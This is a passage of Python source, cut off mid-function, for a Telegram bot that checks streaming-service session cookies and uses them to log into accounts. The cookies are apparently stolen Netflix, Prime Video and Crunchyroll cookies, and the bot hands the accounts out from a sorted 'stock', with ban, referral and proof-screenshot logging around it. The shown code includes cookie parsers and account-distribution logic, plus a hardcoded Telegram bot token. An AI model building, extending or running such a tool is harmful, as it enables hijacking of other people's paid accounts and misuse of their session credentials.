#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Netflix + Prime + Crunchyroll Cookie Checker + Login Bot — v910.1
- Inline Netflix-Bot style menu (outside reply keyboard)
- /start photo/video + status caption + inline buttons
- Proof photos forwarded to LOG_CHANNEL (logs group)
- Ban events + banned user IDs logged to LOG_CHANNEL
- /unban <user_id> admin command
- Netflix TV login: device + plan detection, 10 min proof
- Prime Video: cookie parser, session validation, subscription fetch,
  Smart TV pairing, stock rotation, Prime TV Login flow
- Crunchyroll: cookie parser, stock validation, TV code activation
  via activate.crunchyroll.com, device + plan detection, 10 min proof
- Surrogate-safe UTF-8 encoding
- Timezone-aware UTC timestamps
- Hardened cookie checker
- Fixed ghost "Job running" + /cancel
"""

from __future__ import annotations

import sys
try:
    sys.stdout.reconfigure(line_buffering=True)
    sys.stderr.reconfigure(line_buffering=True)
except Exception:
    pass

import os
import re
import io
import json
import time
import uuid
import zipfile
import hashlib
import logging
import threading
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, date, timezone
from threading import Lock
from typing import Dict, List, Optional, Tuple, Any
from urllib.parse import urlparse, parse_qs

import requests
from requests.exceptions import RequestException, ConnectionError
from http.client import RemoteDisconnected
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ═══════════════════ CONFIG ═══════════════════
BOT_TOKEN = (
    os.environ.get("NETFLIX_CHECKER_BOT_TOKEN")
    or os.environ.get("BOT_TOKEN")
    or os.environ.get("TELEGRAM_BOT_TOKEN")
    or "8989584440:AAHo2QSY5iz2Q5wFnRh_Gs-5XPhI8JNzHcc"
)
ADMIN_IDS = [
    int(x)
    for x in os.environ.get("ADMIN_IDS", "7734153365,8650663283,8406082965").split(",")
    if x.strip().isdigit()
]
MAX_THREADS = int(os.environ.get("MAX_THREADS", "15"))
MAX_RETRIES = 3
REQUEST_TIMEOUT = 18
DAILY_LINK_LIMIT = int(os.environ.get("DAILY_LINK_LIMIT", "5"))
API = f"https://api.telegram.org/bot{BOT_TOKEN}"

DATA_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "nfc_bot_data")
os.makedirs(DATA_DIR, exist_ok=True)
STORE_FILE = os.path.join(DATA_DIR, "cookie_store.json")
USAGE_FILE = os.path.join(DATA_DIR, "usage.json")
PENDING_FILE = os.path.join(DATA_DIR, "pending.json")
BANS_FILE = os.path.join(DATA_DIR, "bans.json")
USERS_FILE = os.path.join(DATA_DIR, "users.json")
PROFILES_FILE = os.path.join(DATA_DIR, "profiles.json")
REFERRALS_FILE = os.path.join(DATA_DIR, "referrals.json")
PRIME_STORE_FILE = os.path.join(DATA_DIR, "prime_store.json")
CR_STORE_FILE = os.path.join(DATA_DIR, "crunchyroll_store.json")

PROOF_CHANNEL      = os.environ.get("PROOF_CHANNEL", "@LOGGERSSSSS")
PROOF_TIMEOUT_SEC  = int(os.environ.get("PROOF_TIMEOUT_SEC", "900"))
TV_PROOF_TIMEOUT_SEC = int(os.environ.get("TV_PROOF_TIMEOUT_SEC", "600"))
BAN_DAYS           = int(os.environ.get("BAN_DAYS", "2"))
DEV_LINK           = os.environ.get("DEV_LINK", "https://t.me/uifoe")
BOT_USERNAME       = os.environ.get("BOT_USERNAME", "FLIX_ACTIVATIOR_BOT")
REFERRAL_CHECKS    = int(os.environ.get("REFERRAL_CHECKS", "5"))

START_MEDIA      = os.environ.get("START_MEDIA", "").strip()
START_MEDIA_TYPE = os.environ.get("START_MEDIA_TYPE", "auto").strip().lower()

LOG_CHANNEL = os.environ.get("LOG_CHANNEL", "@LOGGERSSSSS")

REQUIRED_CHANNELS: list = [
    {"name": "➥NF LOGS", "join": "https://t.me/LOGGERSSSSS", "check": "@LOGGERSSSSS"},
    {"name": "➥VIP Lounge", "join": "https://t.me/+a7AO65-JtOljNWU1", "check": "-1003817403496"},
    {"name": "➥NF LOGS", "join": "https://t.me/+VB6i8aT_Puc5Mzhk", "check": "-1004343585125"},
]

PREMIUM_CHECKS = int(os.environ.get("PREMIUM_CHECKS", "500"))
DEFAULT_CHECKS = int(os.environ.get("DEFAULT_CHECKS", "999999"))

UA_WEB = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)
UA_ANDROID = "com.netflix.mediaclient/63884 (Linux; U; Android 13)"
PV_BROWSER_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
)
AMZ_CBL_URL = "https://www.amazon.com/a/code"
DEF_PV_HDRS = {
    "User-Agent": PV_BROWSER_UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

CR_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)
CR_ACTIVATE_URL = "https://activate.crunchyroll.com"
CR_API_BASE = "https://www.crunchyroll.com"

logging.basicConfig(format="%(asctime)s | %(levelname)s | %(message)s", level=logging.INFO)
log = logging.getLogger("nfc_bot")

_session = requests.Session()
_file_lock = Lock()

user_jobs: Dict[int, dict] = {}
jobs_lock = Lock()
live_hits: Dict[int, List[dict]] = {}
hits_lock = Lock()
pending_state: Dict[int, dict] = {}
state_lock = Lock()
_check_usernames: Dict[int, str] = {}

JOB_STALE_SEC = 15 * 60

PLAN_ICON = {"premium": "👑", "standard": "⭐", "basic": "📺", "mobile": "📱", "other": "🔹"}
PLAN_LABEL = {"premium": "高级", "standard": "标准", "basic": "基础", "mobile": "移动", "other": "其他"}


def _plan_icon(name: str) -> str:
    return PLAN_ICON.get((name or "").lower(), "🎬")


# ═══════════════════ TIME + ENCODING HELPERS ═══════════════════
def utc_now() -> datetime:
    return datetime.now(timezone.utc)


def utc_iso_z() -> str:
    return utc_now().isoformat().replace("+00:00", "Z")


def utc_ts() -> str:
    return utc_now().strftime("%Y-%m-%dT%H:%M:%S")


def strip_surrogates(s: str) -> str:
    if not isinstance(s, str):
        s = str(s)
    return s.encode("utf-8", errors="ignore").decode("utf-8", errors="ignore")


def safe_encode(s: str) -> bytes:
    return strip_surrogates(s).encode("utf-8", errors="ignore")


# ═══════════════════ STORAGE ═══════════════════
def _load(path, default):
    with _file_lock:
        if not os.path.exists(path):
            return default
        try:
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                return json.load(f)
        except Exception:
            return default


def _save(path, data):
    with _file_lock:
        tmp = path + ".tmp"
        with open(tmp, "w", encoding="utf-8", errors="replace") as f:
            json.dump(data, f, indent=2, ensure_ascii=False)
        os.replace(tmp, path)


def load_store() -> dict:
    data = _load(STORE_FILE, {"premium": [], "standard": [], "basic": [], "mobile": [], "other": []})
    for k in ("premium", "standard", "basic", "mobile", "other"):
        data.setdefault(k, [])
    return data


def save_store(data):
    _save(STORE_FILE, data)


def load_usage() -> dict:
    return _load(USAGE_FILE, {})


def save_usage(data):
    _save(USAGE_FILE, data)


def load_bans() -> dict:
    return _load(BANS_FILE, {})


def save_bans(data):
    _save(BANS_FILE, data)


def is_banned(uid: int) -> tuple:
    bans = load_bans()
    rec = bans.get(str(uid))
    if not rec:
        return False, ""
    until = float(rec.get("until") or 0)
    if until and time.time() > until:
        bans.pop(str(uid), None)
        save_bans(bans)
        return False, ""
    reason = rec.get("reason") or "banned"
    left = max(0, int(until - time.time())) if until else 0
    hours = left // 3600
    return True, f"{reason} ({hours}h left)" if until else reason


def track_user(uid: int, username: str = "", full_name: str = ""):
    users = _load(USERS_FILE, {})
    key = str(uid)
    rec = users.get(key) or {}
    rec["id"] = uid
    if username:
        rec["username"] = strip_surrogates(username)
    if full_name:
        rec["name"] = strip_surrogates(full_name)
    rec["last_seen"] = utc_iso_z()
    users[key] = rec
    _save(USERS_FILE, users)


def log_ban_event(uid: int, username: str, reason: str, days: int, until_ts: float,
                  by: str = "system"):
    if not LOG_CHANNEL:
        return
    until_dt = datetime.fromtimestamp(until_ts, timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    uname = f"@{strip_surrogates(username)}" if username else "—"
    text = (
        "🚫 <b>USER BANNED</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "<blockquote>"
        f"👤 <b>User:</b> {uname}\n"
        f"🆔 <b>ID:</b> <code>{uid}</code>\n"
        f"📝 <b>Reason:</b> {strip_surrogates(reason)}\n"
        f"⏳ <b>Duration:</b> {days} day(s)\n"
        f"📅 <b>Until:</b> <code>{until_dt}</code>\n"
        f"⚙️ <b>By:</b> {strip_surrogates(by)}\n"
        f"🕐 <b>At:</b> <code>{utc_ts()}</code>"
        "</blockquote>"
    )
    try:
        api("sendMessage", {"chat_id": LOG_CHANNEL, "text": text,
                            "parse_mode": "HTML", "disable_web_page_preview": True})
    except Exception:
        pass


def log_unban_event(uid: int, by: str = "admin"):
    if not LOG_CHANNEL:
        return
    text = (
        "✅ <b>USER UNBANNED</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "<blockquote>"
        f"🆔 <b>ID:</b> <code>{uid}</code>\n"
        f"⚙️ <b>By:</b> {strip_surrogates(by)}\n"
        f"🕐 <b>At:</b> <code>{utc_ts()}</code>"
        "</blockquote>"
    )
    try:
        api("sendMessage", {"chat_id": LOG_CHANNEL, "text": text,
                            "parse_mode": "HTML", "disable_web_page_preview": True})
    except Exception:
        pass


def ban_user(uid: int, days: int = BAN_DAYS, reason: str = "no proof screenshot",
             username: str = "", by: str = "system"):
    bans = load_bans()
    until_ts = time.time() + days * 86400
    bans[str(uid)] = {
        "until": until_ts,
        "reason": reason,
        "at": utc_iso_z(),
        "username": strip_surrogates(username),
        "by": by,
    }
    save_bans(bans)
    log_ban_event(uid, username, reason, days, until_ts, by=by)


def unban_user(uid: int, by: str = "admin"):
    bans = load_bans()
    existed = bans.pop(str(uid), None)
    save_bans(bans)
    if existed:
        log_unban_event(uid, by=by)
    return existed is not None


def load_profiles() -> dict:
    return _load(PROFILES_FILE, {})


def save_profiles(data):
    _save(PROFILES_FILE, data)


def get_profile(uid: int) -> dict:
    profiles = load_profiles()
    key = str(uid)
    if key not in profiles:
        profiles[key] = {
            "uid": uid,
            "checks": DEFAULT_CHECKS,
            "premium": False,
            "pending_refs": 0,
            "referrals": 0,
            "joined": utc_iso_z(),
            "referred_by": None,
        }
        save_profiles(profiles)
    return profiles[key]


def save_profile(uid: int, prof: dict):
    profiles = load_profiles()
    profiles[str(uid)] = prof
    save_profiles(profiles)


def deduct_check(uid: int, amount: int = 1) -> bool:
    prof = get_profile(uid)
    if is_admin(uid):
        return True
    if prof.get("premium"):
        return True
    if prof.get("checks", 0) < amount:
        return False
    prof["checks"] = max(0, prof.get("checks", 0) - amount)
    save_profile(uid, prof)
    return True


def add_checks(uid: int, amount: int):
    prof = get_profile(uid)
    prof["checks"] = prof.get("checks", 0) + amount
    save_profile(uid, prof)


def set_premium(uid: int, on: bool):
    prof = get_profile(uid)
    prof["premium"] = on
    if on:
        prof["checks"] = PREMIUM_CHECKS
    save_profile(uid, prof)


def load_referrals() -> dict:
    return _load(REFERRALS_FILE, {})


def save_referrals(data):
    _save(REFERRALS_FILE, data)


def process_referral(new_uid: int, referrer_uid: int):
    if new_uid == referrer_uid:
        return False
    refs = load_referrals()
    if str(new_uid) in refs:
        return False
    refs[str(new_uid)] = referrer_uid
    save_referrals(refs)
    prof = get_profile(referrer_uid)
    prof["pending_refs"] = prof.get("pending_refs", 0) + 1
    save_profile(referrer_uid, prof)
    return True


def claim_referral_rewards(uid: int) -> int:
    prof = get_profile(uid)
    pending = prof.get("pending_refs", 0)
    if pending <= 0:
        return 0
    added = pending * REFERRAL_CHECKS
    prof["checks"] = prof.get("checks", 0) + added
    prof["referrals"] = prof.get("referrals", 0) + pending
    prof["pending_refs"] = 0
    save_profile(uid, prof)
    return added


def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS


def user_daily_count(uid: int) -> int:
    usage = load_usage()
    key = str(uid)
    today = date.today().isoformat()
    u = usage.get(key) or {}
    if u.get("day") != today:
        return 0
    return int(u.get("count", 0))


def inc_user_daily(uid: int) -> int:
    usage = load_usage()
    key = str(uid)
    today = date.today().isoformat()
    u = usage.get(key) or {}
    if u.get("day") != today:
        u = {"day": today, "count": 0}
    u["count"] = int(u.get("count", 0)) + 1
    usage[key] = u
    save_usage(usage)
    return u["count"]


# ═══════════════════ JOB MANAGER ═══════════════════
def _job_is_running(uid: int) -> bool:
    with jobs_lock:
        j = user_jobs.get(uid)
        if not j:
            return False
        if j.get("cancel"):
            return False
        if j.get("done"):
            return False
        started = j.get("started") or 0
        if started and (time.time() - started) > JOB_STALE_SEC:
            j["cancel"] = True
            j["done"] = True
            j["stale"] = True
            return False
        return True


def job_alive(uid: int, job_id: str) -> bool:
    with jobs_lock:
        j = user_jobs.get(uid) or {}
        return j.get("job_id") == job_id and not j.get("cancel")


def spawn_job(kind: str, chat_id: int, user_id: int, status_mid: int, fn, *args):
    job_id = uuid.uuid4().hex[:10]
    with jobs_lock:
        user_jobs[user_id] = {
            "job_id": job_id,
            "kind": kind,
            "done": False,
            "cancel": False,
            "started": time.time(),
            "working_results": [],
        }

    def runner():
        try:
            fn(chat_id, user_id, job_id, *args)
        except Exception as e:
            log.exception("job %s failed", kind)
            if status_mid:
                try:
                    edit_message(
                        chat_id, status_mid,
                        f"❌ <b>Job failed</b>\n<blockquote>{strip_surrogates(str(e))[:200]}</blockquote>",
                        reply_markup=kb([[ibtn("◀️ Main Menu", "menu:main", style="primary")]]),
                    )
                except Exception:
                    pass
        finally:
            with jobs_lock:
                j = user_jobs.get(user_id)
                if j and j.get("job_id") == job_id:
                    j["done"] = True

    threading.Thread(target=runner, daemon=True).start()
    return job_id


def handle_cancel(chat_id: int, user_id: int):
    had = False
    with state_lock:
        st = pending_state.get(user_id)
        if st and st.get("mode") == "await_proof":
            send_message(
                chat_id,
                "📸 <b>Proof required.</b>\n<blockquote>Send the screenshot photo to finish this step.</blockquote>",
                reply_markup=main_menu_inline(user_id),
            )
            return
        if st:
            pending_state.pop(user_id, None)
            had = True

    with jobs_lock:
        j = user_jobs.get(user_id)
        if j:
            if not j.get("done"):
                j["cancel"] = True
                j["done"] = True
                j["cancelled_at"] = time.time()
                had = True
            elif j.get("raw"):
                j["raw"] = None
                had = True
            if j.get("cancel"):
                had = True

    if had:
        send_message(chat_id, "🛑 <b>Cancelled.</b>", reply_markup=main_menu_inline(user_id))
    else:
        send_message(chat_id, "✅ <b>No active task.</b>", reply_markup=main_menu_inline(user_id))


# ═══════════════════ TELEGRAM API ═══════════════════
def api(method, data=None, files=None, timeout=60):
    try:
        if files:
            r = _session.post(f"{API}/{method}", data=data or {}, files=files, timeout=timeout)
        else:
            r = _session.post(f"{API}/{method}", json=data or {}, timeout=timeout)
        return r.json()
    except Exception as e:
        log.error("API %s: %s", method, e)
        return {"ok": False}


def kb(rows):
    return {"inline_keyboard": rows}


def btn(text, data, style=None):
    b = {"text": text, "callback_data": data}
    if style:
        b["style"] = style
    return b


def ibtn(text, data=None, url=None, style=None):
    b = {"text": text}
    if url:
        b["url"] = url
    else:
        b["callback_data"] = data
    if style:
        b["style"] = style
    return b


def remove_kb():
    return {"remove_keyboard": True}


def _strip_button_styles(markup):
    if not isinstance(markup, dict):
        return markup
    try:
        m = json.loads(json.dumps(markup))
    except Exception:
        return markup
    for row in m.get("inline_keyboard", []) or []:
        for b in row:
            if isinstance(b, dict):
                b.pop("style", None)
    return m


def _send_with_style_fallback(payload, method="sendMessage"):
    j = api(method, payload)
    if not j.get("ok") and payload.get("reply_markup"):
        desc = str(j.get("description") or "").lower()
        if "style" in desc or "keyboard" in desc:
            payload = dict(payload)
            payload["reply_markup"] = _strip_button_styles(payload["reply_markup"])
            j = api(method, payload)
    return j


def send_message(chat_id, text, reply_markup=None, parse_mode="HTML"):
    payload = {
        "chat_id": chat_id,
        "text": strip_surrogates(text)[:4090],
        "parse_mode": parse_mode,
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    j = _send_with_style_fallback(payload, "sendMessage")
    return j["result"]["message_id"] if j.get("ok") else None


def edit_message(chat_id, message_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": strip_surrogates(text)[:4090],
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    j = _send_with_style_fallback(payload, "editMessageText")
    return bool(j.get("ok"))


def delete_message(chat_id, message_id):
    api("deleteMessage", {"chat_id": chat_id, "message_id": message_id})


def answer_callback(cq_id, text=""):
    api("answerCallbackQuery", {"callback_query_id": cq_id, "text": text[:200]})


def send_document(chat_id, file_bytes, filename, caption="", reply_markup=None):
    data = {
        "chat_id": str(chat_id),
        "caption": strip_surrogates(caption)[:1020],
        "parse_mode": "HTML",
    }
    if reply_markup:
        data["reply_markup"] = json.dumps(reply_markup)
    api("sendDocument", data, files={"document": (filename, file_bytes)}, timeout=120)


def download_file(file_id):
    j = api("getFile", {"file_id": file_id})
    if not j.get("ok"):
        return None
    path = j["result"].get("file_path")
    if not path:
        return None
    try:
        r = _session.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{path}", timeout=120)
        r.raise_for_status()
        return r.content
    except Exception:
        return None


def dismiss_reply_kb(chat_id):
    mid = send_message(chat_id, "🎬", reply_markup=remove_kb())
    if mid:
        delete_message(chat_id, mid)


# ── /start photo/video + caption + inline menu ─────────────────────────────
def _media_kind(value: str) -> str:
    if START_MEDIA_TYPE in ("photo", "video"):
        return START_MEDIA_TYPE
    low = value.lower().split("?")[0]
    if low.endswith((".mp4", ".mov", ".m4v", ".webm", ".mkv")):
        return "video"
    return "photo"


def send_start_card(chat_id, caption, reply_markup=None):
    caption = strip_surrogates(caption)
    if not START_MEDIA:
        return send_message(chat_id, caption, reply_markup=reply_markup) is not None

    kind = _media_kind(START_MEDIA)
    method = "sendVideo" if kind == "video" else "sendPhoto"
    field = "video" if kind == "video" else "photo"
    cap = caption or ""
    if len(cap) > 1024:
        cap = cap[:1020] + "…"

    try:
        if os.path.exists(START_MEDIA) and os.path.isfile(START_MEDIA):
            data = {"chat_id": str(chat_id), "caption": cap, "parse_mode": "HTML"}
            if reply_markup:
                data["reply_markup"] = json.dumps(reply_markup)
            with open(START_MEDIA, "rb") as fh:
                j = api(method, data, files={field: (os.path.basename(START_MEDIA), fh)}, timeout=120)
            if j.get("ok"):
                return True
            if reply_markup:
                with open(START_MEDIA, "rb") as fh2:
                    data2 = dict(data)
                    data2["reply_markup"] = json.dumps(_strip_button_styles(reply_markup))
                    j = api(method, data2, files={field: (os.path.basename(START_MEDIA), fh2)}, timeout=120)
                return bool(j.get("ok"))

        payload = {
            "chat_id": chat_id,
            "caption": cap,
            "parse_mode": "HTML",
            field: START_MEDIA,
        }
        if reply_markup:
            payload["reply_markup"] = reply_markup
        j = _send_with_style_fallback(payload, method)
        if j.get("ok"):
            return True
    except Exception as e:
        log.error("start media failed: %s", e)

    return send_message(chat_id, caption, reply_markup=reply_markup) is not None


# ═══════════════════ FORCE JOIN ═══════════════════
def join_gate_kb():
    rows = [[ibtn(f"➕ Join {ch['name']}", url=ch["join"], style="primary")]
            for ch in REQUIRED_CHANNELS]
    rows.append([ibtn("✅ I Joined — Verify", "fj_verify", style="success")])
    return {"inline_keyboard": rows}


def check_force_join(user_id: int) -> list:
    if not REQUIRED_CHANNELS:
        return []
    missing = []
    for ch in REQUIRED_CHANNELS:
        check = ch.get("check", "")
        if not check:
            continue
        try:
            j = api("getChatMember", {"chat_id": check, "user_id": user_id})
            status = j.get("result", {}).get("status", "")
            if status not in ("member", "administrator", "creator"):
                missing.append(ch)
        except Exception:
            missing.append(ch)
    return missing


def _normalize_channel_ref(ref: str) -> list:
    refs = []
    ch = (ref or "").strip()
    if not ch:
        return refs
    if "t.me/+" in ch or ch.startswith("+"):
        return refs
    if "t.me/" in ch:
        slug = ch.rstrip("/").split("/")[-1]
        if slug.startswith("+"):
            return refs
        ch = slug
    if ch.lstrip("-").isdigit():
        refs.append(int(ch))
        return refs
    uname = ch if ch.startswith("@") else f"@{ch}"
    refs.append(uname)
    j = api("getChat", {"chat_id": uname})
    if j.get("ok"):
        cid = (j.get("result") or {}).get("id")
        if cid is not None:
            refs.insert(0, int(cid))
    return refs


def check_user_in_channel(uid: int, channel: str) -> tuple:
    cands = _normalize_channel_ref(channel)
    if not cands:
        ch = (channel or "")
        if "t.me/+" in ch or "+" in ch:
            return False, "private invite link only — admin must add -100… id"
        return False, "invalid channel ref"
    last_err = "unknown"
    for chat_id in cands:
        j = api("getChatMember", {"chat_id": chat_id, "user_id": uid})
        if not j.get("ok"):
            last_err = str(j.get("description") or "getChatMember failed")
            continue
        status = (j.get("result") or {}).get("status") or ""
        if status in ("member", "administrator", "creator", "restricted"):
            return True, status
        if status in ("left", "kicked", "chat member not found"):
            return False, "not joined yet"
        return False, status or "not joined"
    low = last_err.lower()
    if "not enough rights" in low or "admin" in low:
        return False, "bot needs admin rights in channel"
    if "chat not found" in low or "username" in low:
        return False, f"channel not found — bot must be in channel: {last_err}"
    return False, last_err


def check_channel_entry(uid: int, ch: dict) -> tuple:
    tried = []
    last = "no channel id stored"
    for key in ("id", "username", "link"):
        val = ch.get(key)
        if not val:
            continue
        s = str(val).strip()
        if s in tried:
            continue
        tried.append(s)
        ok, detail = check_user_in_channel(uid, s)
        if ok:
            return True, detail
        last = detail
    return False, last


def resolve_chat_id(channel: str):
    cands = _normalize_channel_ref(channel)
    if not cands:
        ch = (channel or "").strip()
        if "t.me/+" in ch or "/+" in ch:
            return None, "private invite — add -100 channel id (bot admin required)"
        return None, "empty/invalid channel"
    for c in cands:
        if isinstance(c, int):
            return c, ""
    return cands[0], ""


# ═══════════════════ PROOF / LOGS FORWARDING ═══════════════════
def send_photo_bytes(chat_id, photo_bytes, caption="", reply_markup=None):
    data = {"chat_id": str(chat_id), "caption": strip_surrogates(caption)[:1020], "parse_mode": "HTML"}
    if reply_markup:
        data["reply_markup"] = json.dumps(reply_markup)
    return api("sendPhoto", data, files={"photo": ("proof.jpg", photo_bytes)}, timeout=60)


def forward_proof_to_channel(uid: int, username: str, full_name: str,
                             photo_file_id: str, meta: dict, kind: str):
    if not LOG_CHANNEL:
        return

    email   = strip_surrogates(meta.get("email") or "—")
    plan    = strip_surrogates(meta.get("plan") or "—")
    country = strip_surrogates(meta.get("country") or "—")
    ts      = utc_ts()
    code    = strip_surrogates(meta.get("code") or "")
    device  = strip_surrogates(meta.get("device") or "")

    uname = f"@{strip_surrogates(username)}" if username else f"<code>{uid}</code>"

    lines = [
        f"👤 <b>User:</b> {uname}",
        f"🆔 <b>ID:</b> <code>{uid}</code>",
        f"📋 <b>Command:</b> <b>{strip_surrogates(kind)}</b>",
        f"📧 <b>Email:</b> <code>{email}</code>",
        f"📦 <b>Plan:</b> <b>{plan}</b>",
        f"🌍 <b>Country:</b> <code>{country}</code>",
    ]
    if code:
        lines.append(f"🔢 <b>Code:</b> <code>{code}</code>")
    if device:
        lines.append(f"📱 <b>Device:</b> {device}")
    lines.append(f"🕐 <b>Timestamp:</b> <code>{ts}</code>")

    caption = (
        "📸 <b>Netflix Feedback</b>\n"
        "━━━━━━━━━━━━━━━━━━━━\n\n"
        "<blockquote>" + "\n".join(lines) + "</blockquote>"
    )

    payload = {
        "chat_id": LOG_CHANNEL,
        "photo": photo_file_id,
        "caption": caption[:1020],
        "parse_mode": "HTML",
    }
    j = api("sendPhoto", payload, timeout=60)

    if not j.get("ok"):
        log.warning("proof sendPhoto failed: %s", j.get("description"))
        raw = download_file(photo_file_id)
        if raw:
            send_photo_bytes(LOG_CHANNEL, raw, caption=caption)


def schedule_proof_timeout(uid: int, chat_id: int, kind: str, meta: dict, timeout_sec: int, username: str = ""):
    def _watch():
        time.sleep(timeout_sec)
        with state_lock:
            st = pending_state.get(uid) or {}
            if st.get("mode") != "await_proof":
                return
            if st.get("proof_kind") != kind:
                return
            pending_state.pop(uid, None)
        uname = username
        if not uname:
            users = _load(USERS_FILE, {})
            uname = (users.get(str(uid)) or {}).get("username", "")
        ban_user(uid, BAN_DAYS, f"no {kind} proof in {max(1, timeout_sec // 60)}m",
                 username=uname, by="system")
        send_message(
            chat_id,
            f"🚫 <b>BANNED — {BAN_DAYS} DAYS</b>\n"
            f"<blockquote>❌ No screenshot proof received in time after <b>{kind}</b>\n"
            f"You will be able to use the bot again after {BAN_DAYS} days</blockquote>",
        )
    threading.Thread(target=_watch, daemon=True).start()


def request_proof(chat_id: int, uid: int, kind: str, meta: dict,
                  timeout_sec: int = PROOF_TIMEOUT_SEC, username: str = ""):
    with state_lock:
        pending_state[uid] = {
            "mode": "await_proof",
            "proof_kind": kind,
            "meta": meta,
            "started": time.time(),
            "timeout_sec": timeout_sec,
            "username": username,
        }
    mins = max(1, timeout_sec // 60)
    send_message(
        chat_id,
        "📸 <b>PROOF REQUIRED</b>\n\n"
        "<blockquote>"
        f"📷 Send a screenshot proving the <b>{kind}</b>\n"
        f"⏳ You have <b>{mins} minutes</b>\n"
        f"⚠️ No proof = <b>{BAN_DAYS}-day ban</b>"
        "</blockquote>",
    )
    schedule_proof_timeout(uid, chat_id, kind, meta, timeout_sec, username=username)


# ═══════════════════ LOGGER ═══════════════════
def log_action(username: str, user_id: int, command: str,
               email: str = "", plan: str = "", extra: str = ""):
    if not LOG_CHANNEL:
        return
    uname = f"@{strip_surrogates(username)}" if username else f"<code>{user_id}</code>"
    ts = utc_ts()
    body = [f"👤 <b>User</b>  {uname}",
            f"🪪 <b>ID</b>  <code>{user_id}</code>",
            f"📋 <b>Cmd</b>  <b>{command}</b>"]
    if email: body.append(f"📧 <b>Email</b>  <code>{strip_surrogates(email)}</code>")
    if plan:  body.append(f"📦 <b>Plan</b>  {strip_surrogates(plan)}")
    if extra: body.append(f"📝 <b>Note</b>  {strip_surrogates(extra)}")
    text = ("🎬 <b>Netflix Feedback</b>\n\n"
            "<blockquote>" + "\n".join(body) + "</blockquote>\n\n"
            f"<i>🕐 {ts}</i>")
    try:
        api("sendMessage", {"chat_id": LOG_CHANNEL, "text": strip_surrogates(text),
                            "parse_mode": "HTML", "disable_web_page_preview": True})
    except Exception:
        pass


# ═══════════════════ NETFLIX COOKIE / CHECK ═══════════════════
def _djs(s):
    if not s:
        return s
    s = re.sub(r"\\x([0-9A-Fa-f]{2})", lambda m: chr(int(m.group(1), 16)), s)
    s = re.sub(r"\\u([0-9A-Fa-f]{4})", lambda m: chr(int(m.group(1), 16)), s)
    return strip_surrogates(s)


def _rx(pattern, text, default=""):
    m = re.search(pattern, text)
    return m.group(1) if m else default


def netscape_to_list(content: str) -> list:
    cookies = []
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        fields = line.split("\t")
        if len(fields) >= 7:
            cookies.append({
                "domain": fields[0].replace("www", ""),
                "path": fields[2],
                "secure": fields[3].upper() == "TRUE",
                "expiration": fields[4],
                "name": fields[5],
                "value": fields[6],
            })
    return cookies


def parse_cookie_file(raw: bytes, filename: str = "") -> Optional[list]:
    try:
        text = raw.decode("utf-8", errors="replace").strip()
        if not text:
            return None
        try:
            data = json.loads(text)
            if isinstance(data, list):
                out = [c for c in data if isinstance(c, dict) and "name" in c and "value" in c]
                if out:
                    return out
            if isinstance(data, dict):
                if "name" in data and "value" in data:
                    return [data]
                if any(k in data for k in ("NetflixId", "SecureNetflixId")):
                    cookies = []
                    for k, v in data.items():
                        if isinstance(v, (str, int, float)):
                            cookies.append({
                                "domain": ".netflix.com", "path": "/",
                                "name": str(k), "value": str(v), "secure": True,
                            })
                    if cookies:
                        return cookies
        except json.JSONDecodeError:
            pass

        if "\t" in text:
            blocks = re.split(r"\n\s*\n+", text)
            all_c = []
            for block in blocks:
                c = netscape_to_list(block)
                if c:
                    all_c.extend(c)
            if all_c:
                names = {c["name"] for c in all_c}
                if "NetflixId" in names or "SecureNetflixId" in names:
                    return all_c
            c = netscape_to_list(text)
            if c:
                return c

        if "NetflixId=" in text or "SecureNetflixId=" in text or "NetflixId :" in text:
            cookies = []
            cleaned = text.replace("NetflixId :", "NetflixId=").replace("SecureNetflixId :", "SecureNetflixId=")
            for part in re.split(r"[;\n]", cleaned):
                part = part.strip().strip(",")
                if "=" in part:
                    k, _, v = part.partition("=")
                    k, v = k.strip().strip('"'), v.strip().strip('"').strip(",")
                    if k and v and not k.startswith("#") and len(k) < 80:
                        cookies.append({
                            "domain": ".netflix.com", "path": "/",
                            "name": k, "value": v, "secure": True,
                        })
            if any(c["name"] in ("NetflixId", "SecureNetflixId") for c in cookies):
                return cookies

        if "netflix.com" in text.lower() and "\t" not in text:
            cookies = []
            for m in re.finditer(r'(NetflixId|SecureNetflixId|nfvdid|NetflixIdSecure)\s*[=:]\s*([^\s;,"]+)', text, re.I):
                cookies.append({
                    "domain": ".netflix.com", "path": "/",
                    "name": m.group(1), "value": m.group(2), "secure": True,
                })
            if cookies:
                return cookies
        return None
    except Exception:
        return None


def cookies_to_dict(cookies: list) -> dict:
    return {str(c["name"]): str(c["value"]) for c in cookies if isinstance(c, dict) and "name" in c and "value" in c}


def cookies_to_header(cookies: list) -> str:
    return "; ".join(f"{c['name']}={c['value']}" for c in cookies if isinstance(c, dict) and "name" in c)


def cookie_fingerprint(cookies: list) -> str:
    parts = []
    for c in cookies:
        if isinstance(c, dict) and "name" in c and "value" in c:
            parts.append(f"{c['name']}={c['value']}")
